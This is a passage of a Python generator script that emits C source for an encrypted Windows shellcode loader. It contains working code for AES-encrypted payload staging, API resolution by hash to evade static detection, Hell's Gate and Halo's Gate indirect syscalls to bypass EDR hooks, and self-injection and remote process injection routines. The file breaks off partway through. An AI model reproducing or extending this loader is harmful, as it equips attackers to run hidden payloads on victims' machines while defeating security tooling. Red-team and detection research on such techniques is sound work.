#!/usr/bin/env python3
"""WhisperLoadGen: emit a self-contained Windows x64 shellcode loader (C).

Encrypts raw shellcode with AES-256-CBC (random per-generation key by
default), resolves every Nt*/Rtl* API by CRC32B hash (no GetProcAddress /
GetModuleHandle), allocates PAGE_READWRITE then flips to PAGE_EXECUTE_READ
(RW->RX, never RWX), and optionally cross-compiles with mingw-w64.
"""

import argparse
import os
import random
import re
import shutil
import struct
import subprocess
import sys
import time
from pathlib import Path

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

MATRIX_BANNER = """- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
|                                                                                       |
|  #   # #   # #####  #### ####  ##### ####  #      ###   ###  ####   #### ##### #   #  |
|  #   # #   #   #   #     #   # #     #   # #     #   # #   # #   # #     #     ##  #  |
|  # # # #####   #    #### ####  ####  ####  #     #   # ##### #   # # ### ####  # # #  |
|  # # # #   #   #       # #     #     #  #  #     #   # #   # #   # #   # #     #  ##  |
|  # # # #   # ##### ####  #     ##### #   # #####  ###  #   # ####   #### ##### #   #  |
|                                                                                       |
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -"""

MATRIX_TAGLINE = """+--------------------------+
| Follow the white rabbit. |
+--------------------------+"""

# ANSI SGR escapes for the Matrix palette (only emitted to a TTY).
_MATRIX_BRIGHT = "\033[92m"
_MATRIX_GREEN = "\033[32m"
_MATRIX_HEAD = "\033[97m"
_MATRIX_RESET = "\033[0m"

# Single-width glyphs for the --help digital-rain intro.  Katakana would be
# double-width and break the ANSI cursor math, so the animation is ASCII-only.
_MATRIX_CODE = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz#$%&*+-./:;<=>?@"

# ---------------------------------------------------------------------------
# CRC32B (identical to upstream WhisperLoader Crc32bHasher.py)
# ---------------------------------------------------------------------------

_INITIAL_HASH = 0xFFFFFFFF
_CRC_POLYNOMIAL = 0xEDB88320
_MASK32 = 0xFFFFFFFF


def crc32b(data: bytes, fold_case: bool) -> int:
    """Standard CRC-32/ISO-HDLC.  fold_case lowers uppercase ASCII A-Z."""
    h = _INITIAL_HASH
    for b in data:
        if fold_case and 0x41 <= b <= 0x5A:  # 'A'..'Z'
            b += 0x20
        h ^= b
        for _ in range(8):
            h = ((h >> 1) ^ (_CRC_POLYNOMIAL & (0 - (h & 1)))) & _MASK32
    return (~h) & _MASK32


def to_token(s: str) -> str:
    """Strip non-alphanumeric chars and uppercase: ntdll.dll -> NTDLLDLL."""
    return re.sub(r"[^A-Za-z0-9]", "", s).upper()


# Ground-truth vectors from upstream Common.h
assert crc32b(b"NtOpenProcess", False) == 0xDBF381B5
assert crc32b(b"ntdll.dll", True) == 0x84C05E40

# ---------------------------------------------------------------------------
# AES-256-CBC (generator side)
# ---------------------------------------------------------------------------


def encrypt_payload(plain: bytes, key: bytes, iv: bytes) -> bytes:
    """PKCS#7 pad, AES-256-CBC encrypt, return <u32 LE len> + ciphertext."""
    pad = 16 - (len(plain) % 16)
    padded = plain + bytes([pad]) * pad
    enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    ct = enc.update(padded) + enc.finalize()
    return struct.pack("<I", len(plain)) + ct


# ---------------------------------------------------------------------------
# API registry (technique -> hashed NT API list; common Rtl always added)
# ---------------------------------------------------------------------------

TECHNIQUE_APIS = {
    "self": ["NtAllocateVirtualMemory", "NtProtectVirtualMemory"],
    "crt": [
        "NtOpenProcess", "NtAllocateVirtualMemory", "NtWriteVirtualMemory",
        "NtProtectVirtualMemory", "NtCreateThreadEx", "NtClose",
        "NtQuerySystemInformation",
    ],
    "apc": [
        "NtOpenProcess", "NtAllocateVirtualMemory", "NtWriteVirtualMemory",
        "NtProtectVirtualMemory", "NtGetNextThread", "NtQueueApcThread",
        "NtAlertThread", "NtClose", "NtQuerySystemInformation",
    ],
    "hijack": [
        "NtOpenProcess", "NtGetNextThread", "NtSuspendThread",
        "NtAllocateVirtualMemory", "NtWriteVirtualMemory",
        "NtProtectVirtualMemory", "NtGetContextThread", "NtSetContextThread",
        "NtResumeThread", "NtClose", "NtQuerySystemInformation",
    ],
}

COMMON_RTL = ["RtlMoveMemory", "RtlFillMemory"]

# Function-pointer type, no outer parens.  Used for both the cast
# "(" + sig + ")" and the declaration (name spliced in after the '*').
NT_SIGS = {
    "NtAllocateVirtualMemory": "NTSTATUS(NTAPI*)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG)",
    "NtProtectVirtualMemory": "NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG)",
    "NtWriteVirtualMemory": "NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, ULONG, PULONG)",
    "NtOpenProcess": "NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID)",
    "NtCreateThreadEx": "NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID)",
    "NtClose": "NTSTATUS(NTAPI*)(HANDLE)",
    "NtGetNextThread": "NTSTATUS(NTAPI*)(HANDLE, HANDLE, ACCESS_MASK, ULONG, ULONG, PHANDLE)",
    "NtQueueApcThread": "NTSTATUS(NTAPI*)(HANDLE, PIO_APC_ROUTINE, PVOID, PVOID, PVOID)",
    "NtAlertThread": "NTSTATUS(NTAPI*)(HANDLE)",
    "NtSuspendThread": "NTSTATUS(NTAPI*)(HANDLE, PULONG)",
    "NtGetContextThread": "NTSTATUS(NTAPI*)(HANDLE, PCONTEXT)",
    "NtSetContextThread": "NTSTATUS(NTAPI*)(HANDLE, PCONTEXT)",
    "NtResumeThread": "NTSTATUS(NTAPI*)(HANDLE, PULONG)",
    "NtQuerySystemInformation": "NTSTATUS(NTAPI*)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG)",
}

RTL_SIGS = {
    "RtlMoveMemory": "void(NTAPI*)(PVOID, const VOID*, SIZE_T)",
    "RtlFillMemory": "void(NTAPI*)(PVOID, SIZE_T, BYTE)",
}


def _cast(name: str) -> str:
    return "(" + NT_SIGS[name] + ")"


def _fnptr_decl(name: str) -> str:
    # "NTSTATUS(NTAPI*)(...)" -> "NTSTATUS(NTAPI* pName)(...)"
    return NT_SIGS[name].replace("*)", "* p" + name + ")")


# ---------------------------------------------------------------------------
# AES S-box / inverse S-box / Rcon (public-domain tiny-AES-c values)
# ---------------------------------------------------------------------------

SBOX = [
    0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7, 0xab, 0x76,
    0xca, 0x82, 0xc9, 0x7d, 0xfa, 0x59, 0x47, 0xf0, 0xad, 0xd4, 0xa2, 0xaf, 0x9c, 0xa4, 0x72, 0xc0,
    0xb7, 0xfd, 0x93, 0x26, 0x36, 0x3f, 0xf7, 0xcc, 0x34, 0xa5, 0xe5, 0xf1, 0x71, 0xd8, 0x31, 0x15,
    0x04, 0xc7, 0x23, 0xc3, 0x18, 0x96, 0x05, 0x9a, 0x07, 0x12, 0x80, 0xe2, 0xeb, 0x27, 0xb2, 0x75,
    0x09, 0x83, 0x2c, 0x1a, 0x1b, 0x6e, 0x5a, 0xa0, 0x52, 0x3b, 0xd6, 0xb3, 0x29, 0xe3, 0x2f, 0x84,
    0x53, 0xd1, 0x00, 0xed, 0x20, 0xfc, 0xb1, 0x5b, 0x6a, 0xcb, 0xbe, 0x39, 0x4a, 0x4c, 0x58, 0xcf,
    0xd0, 0xef, 0xaa, 0xfb, 0x43, 0x4d, 0x33, 0x85, 0x45, 0xf9, 0x02, 0x7f, 0x50, 0x3c, 0x9f, 0xa8,
    0x51, 0xa3, 0x40, 0x8f, 0x92, 0x9d, 0x38, 0xf5, 0xbc, 0xb6, 0xda, 0x21, 0x10, 0xff, 0xf3, 0xd2,
    0xcd, 0x0c, 0x13, 0xec, 0x5f, 0x97, 0x44, 0x17, 0xc4, 0xa7, 0x7e, 0x3d, 0x64, 0x5d, 0x19, 0x73,
    0x60, 0x81, 0x4f, 0xdc, 0x22, 0x2a, 0x90, 0x88, 0x46, 0xee, 0xb8, 0x14, 0xde, 0x5e, 0x0b, 0xdb,
    0xe0, 0x32, 0x3a, 0x0a, 0x49, 0x06, 0x24, 0x5c, 0xc2, 0xd3, 0xac, 0x62, 0x91, 0x95, 0xe4, 0x79,
    0xe7, 0xc8, 0x37, 0x6d, 0x8d, 0xd5, 0x4e, 0xa9, 0x6c, 0x56, 0xf4, 0xea, 0x65, 0x7a, 0xae, 0x08,
    0xba, 0x78, 0x25, 0x2e, 0x1c, 0xa6, 0xb4, 0xc6, 0xe8, 0xdd, 0x74, 0x1f, 0x4b, 0xbd, 0x8b, 0x8a,
    0x70, 0x3e, 0xb5, 0x66, 0x48, 0x03, 0xf6, 0x0e, 0x61, 0x35, 0x57, 0xb9, 0x86, 0xc1, 0x1d, 0x9e,
    0xe1, 0xf8, 0x98, 0x11, 0x69, 0xd9, 0x8e, 0x94, 0x9b, 0x1e, 0x87, 0xe9, 0xce, 0x55, 0x28, 0xdf,
    0x8c, 0xa1, 0x89, 0x0d, 0xbf, 0xe6, 0x42, 0x68, 0x41, 0x99, 0x2d, 0x0f, 0xb0, 0x54, 0xbb, 0x16,
]

RSBOX = [
    0x52, 0x09, 0x6a, 0xd5, 0x30, 0x36, 0xa5, 0x38, 0xbf, 0x40, 0xa3, 0x9e, 0x81, 0xf3, 0xd7, 0xfb,
    0x7c, 0xe3, 0x39, 0x82, 0x9b, 0x2f, 0xff, 0x87, 0x34, 0x8e, 0x43, 0x44, 0xc4, 0xde, 0xe9, 0xcb,
    0x54, 0x7b, 0x94, 0x32, 0xa6, 0xc2, 0x23, 0x3d, 0xee, 0x4c, 0x95, 0x0b, 0x42, 0xfa, 0xc3, 0x4e,
    0x08, 0x2e, 0xa1, 0x66, 0x28, 0xd9, 0x24, 0xb2, 0x76, 0x5b, 0xa2, 0x49, 0x6d, 0x8b, 0xd1, 0x25,
    0x72, 0xf8, 0xf6, 0x64, 0x86, 0x68, 0x98, 0x16, 0xd4, 0xa4, 0x5c, 0xcc, 0x5d, 0x65, 0xb6, 0x92,
    0x6c, 0x70, 0x48, 0x50, 0xfd, 0xed, 0xb9, 0xda, 0x5e, 0x15, 0x46, 0x57, 0xa7, 0x8d, 0x9d, 0x84,
    0x90, 0xd8, 0xab, 0x00, 0x8c, 0xbc, 0xd3, 0x0a, 0xf7, 0xe4, 0x58, 0x05, 0xb8, 0xb3, 0x45, 0x06,
    0xd0, 0x2c, 0x1e, 0x8f, 0xca, 0x3f, 0x0f, 0x02, 0xc1, 0xaf, 0xbd, 0x03, 0x01, 0x13, 0x8a, 0x6b,
    0x3a, 0x91, 0x11, 0x41, 0x4f, 0x67, 0xdc, 0xea, 0x97, 0xf2, 0xcf, 0xce, 0xf0, 0xb4, 0xe6, 0x73,
    0x96, 0xac, 0x74, 0x22, 0xe7, 0xad, 0x35, 0x85, 0xe2, 0xf9, 0x37, 0xe8, 0x1c, 0x75, 0xdf, 0x6e,
    0x47, 0xf1, 0x1a, 0x71, 0x1d, 0x29, 0xc5, 0x89, 0x6f, 0xb7, 0x62, 0x0e, 0xaa, 0x18, 0xbe, 0x1b,
    0xfc, 0x56, 0x3e, 0x4b, 0xc6, 0xd2, 0x79, 0x20, 0x9a, 0xdb, 0xc0, 0xfe, 0x78, 0xcd, 0x5a, 0xf4,
    0x1f, 0xdd, 0xa8, 0x33, 0x88, 0x07, 0xc7, 0x31, 0xb1, 0x12, 0x10, 0x59, 0x27, 0x80, 0xec, 0x5f,
    0x60, 0x51, 0x7f, 0xa9, 0x19, 0xb5, 0x4a, 0x0d, 0x2d, 0xe5, 0x7a, 0x9f, 0x93, 0xc9, 0x9c, 0xef,
    0xa0, 0xe0, 0x3b, 0x4d, 0xae, 0x2a, 0xf5, 0xb0, 0xc8, 0xeb, 0xbb, 0x3c, 0x83, 0x53, 0x99, 0x61,
    0x17, 0x2b, 0x04, 0x7e, 0xba, 0x77, 0xd6, 0x26, 0xe1, 0x69, 0x14, 0x63, 0x55, 0x21, 0x0c, 0x7d,
]

RCON = [0x8d, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36]

assert len(SBOX) == 256 and len(RSBOX) == 256
assert all(RSBOX[SBOX[i]] == i for i in range(256))


def _c_dec_array(values, per_line=16):
    lines = []
    for i in range(0, len(values), per_line):
        lines.append("    " + ", ".join(str(v) for v in values[i:i + per_line]))
    return "{\n" + ",\n".join(lines) + "\n}"


# AES-256-CBC decrypt core (tiny-AES-c, public domain), memcpy->pRtlMoveMemory.
# Data arrays are decimal literals so the source never contains the byte
# pattern "0x40" (PAGE_EXECUTE_READWRITE); see the no-RWX self-check.
_AES_CORE = r"""
typedef uint8_t state_t[4][4];
typedef struct { uint8_t RoundKey[240]; uint8_t Iv[16]; } AES_ctx;

static const uint8_t sbox[256]  = __SBOX__;
static const uint8_t rsbox[256] = __RSBOX__;
static const uint8_t Rcon[11]   = __RCON__;

#define getSBoxValue(num) (sbox[(num)])
#define getSBoxInvert(num) (rsbox[(num)])

static uint8_t xtime(uint8_t x) {
    return (uint8_t)((x << 1) ^ (((x >> 7) & 1) * 0x1b));
}

static uint8_t Multiply(uint8_t x, uint8_t y) {
    return (uint8_t)(((y & 1) * x) ^
        ((y >> 1 & 1) * xtime(x)) ^
        ((y >> 2 & 1) * xtime(xtime(x))) ^
        ((y >> 3 & 1) * xtime(xtime(xtime(x)))) ^
        ((y >> 4 & 1) * xtime(xtime(xtime(xtime(x))))));
}

static void KeyExpansion(uint8_t* RoundKey, const uint8_t* Key) {
    unsigned i, j, k;
    uint8_t tempa[4];
    for (i = 0; i < 8; ++i) {
        RoundKey[(i * 4) + 0] = Key[(i * 4) + 0];
        RoundKey[(i * 4) + 1] = Key[(i * 4) + 1];
        RoundKey[(i * 4) + 2] = Key[(i * 4) + 2];
        RoundKey[(i * 4) + 3] = Key[(i * 4) + 3];
    }
    for (i = 8; i < 4 * (14 + 1); ++i) {
        k = (i - 1) * 4;
        tempa[0] = RoundKey[k + 0];
        tempa[1] = RoundKey[k + 1];
        tempa[2] = RoundKey[k + 2];
        tempa[3] = RoundKey[k + 3];
        if (i % 8 == 0) {
            {
                const uint8_t u8tmp = tempa[0];
                tempa[0] = tempa[1];
                tempa[1] = tempa[2];
                tempa[2] = tempa[3];
                tempa[3] = u8tmp;
            }
            tempa[0] = getSBoxValue(tempa[0]);
            tempa[1] = getSBoxValue(tempa[1]);
            tempa[2] = getSBoxValue(tempa[2]);
            tempa[3] = getSBoxValue(tempa[3]);
            tempa[0] = (uint8_t)(tempa[0] ^ Rcon[i / 8]);
        }
        if (i % 8 == 4) {
            tempa[0] = getSBoxValue(tempa[0]);
            tempa[1] = getSBoxValue(tempa[1]);
            tempa[2] = getSBoxValue(tempa[2]);
            tempa[3] = getSBoxValue(tempa[3]);
        }
        j = i * 4;
        k = (i - 8) * 4;
        RoundKey[j + 0] = (uint8_t)(RoundKey[k + 0] ^ tempa[0]);
        RoundKey[j + 1] = (uint8_t)(RoundKey[k + 1] ^ tempa[1]);
        RoundKey[j + 2] = (uint8_t)(RoundKey[k + 2] ^ tempa[2]);
        RoundKey[j + 3] = (uint8_t)(RoundKey[k + 3] ^ tempa[3]);
    }
}

static void AddRoundKey(uint8_t round, state_t* state, const uint8_t* RoundKey) {
    uint8_t i, j;
    for (i = 0; i < 4; ++i)
        for (j = 0; j < 4; ++j)
            (*state)[i][j] ^= RoundKey[(round * 16) + (i * 4) + j];
}

static void InvSubBytes(state_t* state) {
    uint8_t i, j;
    for (i = 0; i < 4; ++i)
        for (j = 0; j < 4; ++j)
            (*state)[j][i] = getSBoxInvert((*state)[j][i]);
}

static void InvShiftRows(state_t* state) {
    uint8_t temp;
    temp = (*state)[3][1];
    (*state)[3][1] = (*state)[2][1];
    (*state)[2][1] = (*state)[1][1];
    (*state)[1][1] = (*state)[0][1];
    (*state)[0][1] = temp;
    temp = (*state)[0][2];
    (*state)[0][2] = (*state)[2][2];
    (*state)[2][2] = temp;
    temp = (*state)[1][2];
    (*state)[1][2] = (*state)[3][2];
    (*state)[3][2] = temp;
    temp = (*state)[0][3];
    (*state)[0][3] = (*state)[1][3];
    (*state)[1][3] = (*state)[2][3];
    (*state)[2][3] = (*state)[3][3];
    (*state)[3][3] = temp;
}

static void InvMixColumns(state_t* state) {
    int i;
    uint8_t a, b, c, d;
    for (i = 0; i < 4; ++i) {
        a = (*state)[i][0];
        b = (*state)[i][1];
        c = (*state)[i][2];
        d = (*state)[i][3];
        (*state)[i][0] = (uint8_t)(Multiply(a, 0x0e) ^ Multiply(b, 0x0b) ^ Multiply(c, 0x0d) ^ Multiply(d, 0x09));
        (*state)[i][1] = (uint8_t)(Multiply(a, 0x09) ^ Multiply(b, 0x0e) ^ Multiply(c, 0x0b) ^ Multiply(d, 0x0d));
        (*state)[i][2] = (uint8_t)(Multiply(a, 0x0d) ^ Multiply(b, 0x09) ^ Multiply(c, 0x0e) ^ Multiply(d, 0x0b));
        (*state)[i][3] = (uint8_t)(Multiply(a, 0x0b) ^ Multiply(b, 0x0d) ^ Multiply(c, 0x09) ^ Multiply(d, 0x0e));
    }
}

static void InvCipher(state_t* state, const uint8_t* RoundKey) {
    uint8_t round = 0;
    AddRoundKey(14, state, RoundKey);
    for (round = 13; round > 0; --round) {
        InvShiftRows(state);
        InvSubBytes(state);
        AddRoundKey(round, state, RoundKey);
        InvMixColumns(state);
    }
    InvShiftRows(state);
    InvSubBytes(state);
    AddRoundKey(0, state, RoundKey);
}

static void XorWithIv(uint8_t* buf, const uint8_t* Iv) {
    uint8_t i;
    for (i = 0; i < 16; ++i)
        buf[i] ^= Iv[i];
}

static void AES_init_ctx_iv(AES_ctx* ctx, const uint8_t* key, const uint8_t* iv) {
    KeyExpansion(ctx->RoundKey, key);
    pRtlMoveMemory(ctx->Iv, iv, 16);
}

static void AES_CBC_decrypt_buffer(AES_ctx* ctx, uint8_t* buf, uint32_t length) {
    uint32_t i;
    uint8_t storeNextIv[16];
    for (i = 0; i < length; i += 16) {
        pRtlMoveMemory(storeNextIv, buf, 16);
        InvCipher((state_t*)buf, ctx->RoundKey);
        XorWithIv(buf, ctx->Iv);
        pRtlMoveMemory(ctx->Iv, storeNextIv, 16);
        buf += 16;
    }
}
"""

_DECRYPT_PAYLOAD = r"""
static void DecryptPayload(uint8_t* buf, uint32_t len) {
    AES_ctx ctx;
    AES_init_ctx_iv(&ctx, g_key, g_iv);
    AES_CBC_decrypt_buffer(&ctx, buf, len);
}
"""

# ---------------------------------------------------------------------------
# Resolver + CRC32B (static-detection core)
# ---------------------------------------------------------------------------

_RESOLVER = r"""
/* mingw's LDR_DATA_TABLE_ENTRY omits BaseDllName; use the real x64 layout. */
typedef struct _WLD_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} WLD_LDR_DATA_TABLE_ENTRY, *PWLD_LDR_DATA_TABLE_ENTRY;

static UINT32 HashStringCrc32bA(const char* s) {
    UINT32 crc = 0xFFFFFFFFu;
    while (*s) {
        crc ^= (UINT32)(unsigned char)*s++;
        for (int i = 0; i < 8; i++)
            crc = (crc >> 1) ^ (0xEDB88320u & (0u - (crc & 1u)));
    }
    return crc ^ 0xFFFFFFFFu;
}

static UINT32 HashStringCrc32bWCaseInsensitive(const wchar_t* s) {
    UINT32 crc = 0xFFFFFFFFu;
    while (*s) {
        UINT32 c = (UINT32)*s++;
        if (c >= L'A' && c <= L'Z')
            c += 0x20;
        crc ^= (c & 0xFFu);
        for (int i = 0; i < 8; i++)
            crc = (crc >> 1) ^ (0xEDB88320u & (0u - (crc & 1u)));
    }
    return crc ^ 0xFFFFFFFFu;
}

static PVOID GetNtdllBase(void) {
    PPEB peb = (PPEB)__readgsqword(0x60);
    PLIST_ENTRY head = &peb->Ldr->InMemoryOrderModuleList;
    PLIST_ENTRY entry = head->Flink;
    while (entry != head) {
        PWLD_LDR_DATA_TABLE_ENTRY mod = (PWLD_LDR_DATA_TABLE_ENTRY)
            CONTAINING_RECORD(entry, WLD_LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        if (mod->BaseDllName.Length &&
            HashStringCrc32bWCaseInsensitive(mod->BaseDllName.Buffer) == H_NTDLLDLL)
            return mod->DllBase;
        entry = entry->Flink;
    }
    return NULL;
}

static PVOID ResolveByHash(PVOID hModule, UINT32 nameHash) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)hModule + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)hModule + dir->VirtualAddress);
    DWORD* names = (DWORD*)((PBYTE)hModule + exp->AddressOfNames);
    WORD* ordinals = (WORD*)((PBYTE)hModule + exp->AddressOfNameOrdinals);
    DWORD* funcs = (DWORD*)((PBYTE)hModule + exp->AddressOfFunctions);
    DWORD i;
    for (i = 0; i < exp->NumberOfNames; i++) {
        const char* name = (const char*)((PBYTE)hModule + names[i]);
        if (HashStringCrc32bA(name) == nameHash)
            return (PVOID)((PBYTE)hModule + funcs[ordinals[i]]);
    }
    return NULL;
}
"""

# ---------------------------------------------------------------------------
# Indirect syscalls (Hell's Gate + Halo's Gate)
# ---------------------------------------------------------------------------

_SYSCALL = r"""
/* global (not static): the naked stub references it by symbol name from asm */
ULONG g_Ssn = 0;

/* Halo's Gate: cap the neighbor walk so a heavily hooked or atypical EAT
 * cannot drift far enough to read an unrelated stub's SSN. */
#define HALOS_GATE_MAX_DISTANCE 500

__attribute__((naked))
static NTSTATUS SyscallStub(void) {
    __asm__ volatile(
        ".intel_syntax noprefix;"
        "mov r10, rcx;"
        "mov eax, dword ptr [rip + g_Ssn];"
        "syscall;"
        "ret;"
        ".att_syntax prefix;"
    );
}

static UINT32 GetSyscallNumber(PVOID hNtdll, UINT32 nameHash) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)hNtdll + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)hNtdll + dir->VirtualAddress);
    DWORD* names = (DWORD*)((PBYTE)hNtdll + exp->AddressOfNames);
    WORD* ordinals = (WORD*)((PBYTE)hNtdll + exp->AddressOfNameOrdinals);
    DWORD* funcs = (DWORD*)((PBYTE)hNtdll + exp->AddressOfFunctions);
    int targetIndex = -1;
    DWORD i;
    for (i = 0; i < exp->NumberOfNames; i++) {
        if (HashStringCrc32bA((const char*)((PBYTE)hNtdll + names[i])) == nameHash) {
            targetIndex = (int)i;
            break;
        }
    }
    if (targetIndex < 0)
        return 0;
    {
        PBYTE target = (PBYTE)hNtdll + funcs[ordinals[targetIndex]];
        if (target[0] == 0x4C && target[1] == 0x8B && target[2] == 0xD1 && target[3] == 0xB8)
            return *(UINT32*)(target + 4);
    }
    {
        int j;
        for (j = targetIndex - 1; j >= 0 && (targetIndex - j) <= HALOS_GATE_MAX_DISTANCE; j--) {
            PBYTE a = (PBYTE)hNtdll + funcs[ordinals[j]];
            if (a[0] == 0x4C && a[1] == 0x8B && a[2] == 0xD1 && a[3] == 0xB8)
                return *(UINT32*)(a + 4) - (j - targetIndex);
        }
        for (j = targetIndex + 1; j < (int)exp->NumberOfNames && (j - targetIndex) <= HALOS_GATE_MAX_DISTANCE; j++) {
            PBYTE a = (PBYTE)hNtdll + funcs[ordinals[j]];
            if (a[0] == 0x4C && a[1] == 0x8B && a[2] == 0xD1 && a[3] == 0xB8)
                return *(UINT32*)(a + 4) - (j - targetIndex);
        }
    }
    return 0;
}
"""

# ---------------------------------------------------------------------------
# Technique bodies
# ---------------------------------------------------------------------------

_STAGE_PAYLOAD = r"""
static PVOID StagePayload(SIZE_T* outLen) {
    SIZE_T plainLen = *(PUINT32)g_enc;
    SIZE_T cipherLen = sizeof(g_enc) - 4;
    PVOID buf = NULL;
    SIZE_T bufSize = cipherLen;
    if (!NT_SUCCESS(__CALL_NTALLOC__))
        return NULL;
    pRtlMoveMemory(buf, g_enc + 4, cipherLen);
    DecryptPayload((uint8_t*)buf, (uint32_t)cipherLen);
    pRtlFillMemory((PBYTE)buf + plainLen, cipherLen - plainLen, 0);
    *outLen = plainLen;
    return buf;
}
"""

_WIDE_CONTAINS = r"""
static int WideContainsI(const wchar_t* hay, SIZE_T hayLen, const wchar_t* needle, SIZE_T needleLen) {
    SIZE_T i, j;
    if (needleLen == 0 || needleLen > hayLen)
        return 0;
    for (i = 0; i + needleLen <= hayLen; i++) {
        for (j = 0; j < needleLen; j++) {
            wchar_t a = hay[i + j];
            wchar_t b = needle[j];
            if (a >= L'A' && a <= L'Z') a = (wchar_t)(a + 0x20);
            if (b >= L'A' && b <= L'Z') b = (wchar_t)(b + 0x20);
            if (a != b)
                break;
        }
        if (j == needleLen)
            return 1;
    }
    return 0;
}
"""


def _find_target_code(inv, target):
    if target.isdigit():
        return "static DWORD FindTargetPid(void) {\n    return (DWORD)" + target + ";\n}"

    wstr = c_wstr(target)
    return (
        "static DWORD FindTargetPid(void) {\n"
        "    NTSTATUS status;\n"
        "    ULONG need = 0;\n"
        "    PVOID buf = NULL;\n"
        "    SIZE_T bufSize = 0;\n"
        "    status = " + inv("NtQuerySystemInformation", "(SYSTEM_INFORMATION_CLASS)5, NULL, 0, &need") + ";\n"
        "    if (status != (NTSTATUS)0xC0000004L) /* STATUS_INFO_LENGTH_MISMATCH */\n"
        "        return 0;\n"
        "    bufSize = (SIZE_T)(need + 0x1000);\n"
        "    if (!NT_SUCCESS(" + inv("NtAllocateVirtualMemory", "(HANDLE)-1, &buf, 0, &bufSize, MEM_COMMIT | MEM_RESERVE, PAGE_RW") + "))\n"
        "        return 0;\n"
        "    status = " + inv("NtQuerySystemInformation", "(SYSTEM_INFORMATION_CLASS)5, buf, (ULONG)bufSize, NULL") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 0;\n"
        "    {\n"
        "        PSYSTEM_PROCESS_INFORMATION spi = (PSYSTEM_PROCESS_INFORMATION)buf;\n"
        "        const wchar_t needle[] = " + wstr + ";\n"
        "        SIZE_T needleLen = sizeof(needle) / sizeof(wchar_t) - 1;\n"
        "        for (;;) {\n"
        "            if (spi->ImageName.Length && WideContainsI(spi->ImageName.Buffer, spi->ImageName.Length / sizeof(wchar_t), needle, needleLen))\n"
        "                return (DWORD)(ULONG_PTR)spi->UniqueProcessId;\n"
        "            if (!spi->NextEntryOffset)\n"
        "                break;\n"
        "            spi = (PSYSTEM_PROCESS_INFORMATION)((PBYTE)spi + spi->NextEntryOffset);\n"
        "        }\n"
        "    }\n"
        "    return 0;\n"
        "}\n"
    )


def _open_target_proc(inv):
    return (
        "    cid.UniqueProcess = (HANDLE)(ULONG_PTR)FindTargetPid();\n"
        "    if (!cid.UniqueProcess) {\n"
        "        fprintf(stderr, \"[!] target not found\\n\");\n"
        "        return 1;\n"
        "    }\n"
        "    status = " + inv("NtOpenProcess", "&hProc, PROCESS_ALL_ACCESS, &oa, &cid") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 1;\n"
    )


def _remote_decl():
    return (
        "    HANDLE hProc = NULL;\n"
        "    HANDLE hThread = NULL;\n"
        "    CLIENT_ID cid = {0};\n"
        "    OBJECT_ATTRIBUTES oa = {0};\n"
        "    PVOID region = NULL;\n"
        "    SIZE_T regionSize = plainLen;\n"
        "    ULONG oldProtect = 0;\n"
        "    NTSTATUS status;\n"
        "    oa.Length = sizeof(oa);\n"
    )


def _remote_alloc_write_protect(inv):
    return (
        "    status = " + inv("NtAllocateVirtualMemory", "hProc, &region, 0, &regionSize, MEM_COMMIT | MEM_RESERVE, PAGE_RW") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 1;\n"
        "    status = " + inv("NtWriteVirtualMemory", "hProc, region, code, (ULONG)plainLen, NULL") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 1;\n"
        "    {\n"
        "        SIZE_T sz = plainLen;\n"
        "        status = " + inv("NtProtectVirtualMemory", "hProc, &region, &sz, PAGE_RX, &oldProtect") + ";\n"
        "        if (!NT_SUCCESS(status))\n"
        "            return 1;\n"
        "    }\n"
    )


def _self_body(inv):
    return (
        "static int SelfInject(void) {\n"
        "    SIZE_T plainLen = 0;\n"
        "    PVOID code = StagePayload(&plainLen);\n"
        "    if (!code)\n"
        "        return 1;\n"
        "    {\n"
        "        SIZE_T codeSize = plainLen;\n"
        "        ULONG oldProtect = 0;\n"
        "        if (!NT_SUCCESS(" + inv("NtProtectVirtualMemory", "(HANDLE)-1, &code, &codeSize, PAGE_RX, &oldProtect") + "))\n"
        "            return 1;\n"
        "    }\n"
        "    ((void(*)())code)();\n"
        "    return 0;\n"
        "}\n"
    )


